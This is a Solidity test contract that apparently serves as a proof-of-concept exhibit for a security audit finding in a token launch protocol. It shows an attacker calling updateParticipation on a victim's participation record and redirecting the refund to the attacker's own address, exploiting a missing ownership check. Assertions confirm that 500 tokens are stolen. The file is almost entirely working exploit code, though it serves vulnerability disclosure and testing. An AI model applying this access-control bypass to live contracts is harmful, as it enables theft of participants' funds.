// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_278_L07_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupLaunchGroup();

        // Victim participates normally
        bytes32 victimPartId = testLaunchParticipationId;
        ParticipationRequest memory req = _createParticipationRequest();
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        currency.approve(address(launch), 1000 * 10 ** 18);
        launch.participate(req, sig);
        vm.stopPrank();

        _victim(user1);
        _attacker(user2);
        _protocol(address(launch));

        uint256 attackerBefore = currency.balanceOf(user2);

        // Attacker updates the VICTIM's participation, redirecting the refund to themselves.
        // updateParticipation never checks prevInfo.userAddress == msg.sender.
        UpdateParticipationRequest memory upd = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: victimPartId,
            newLaunchParticipationId: keccak256("attackerPart"),
            userId: testUserId,
            userAddress: user2,
            tokenAmount: 500 * 10 ** 18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory updSig = _signRequest(abi.encode(upd));

        vm.startPrank(user2);
        launch.updateParticipation(upd, updSig);
        vm.stopPrank();

        uint256 stolen = currency.balanceOf(user2) - attackerBefore;
        assertEq(stolen, 500 * 10 ** 18, "no refund stolen");
        assertEq(currency.balanceOf(user1), 1000 * 10 ** 18, "victim balance unchanged");
    }
}
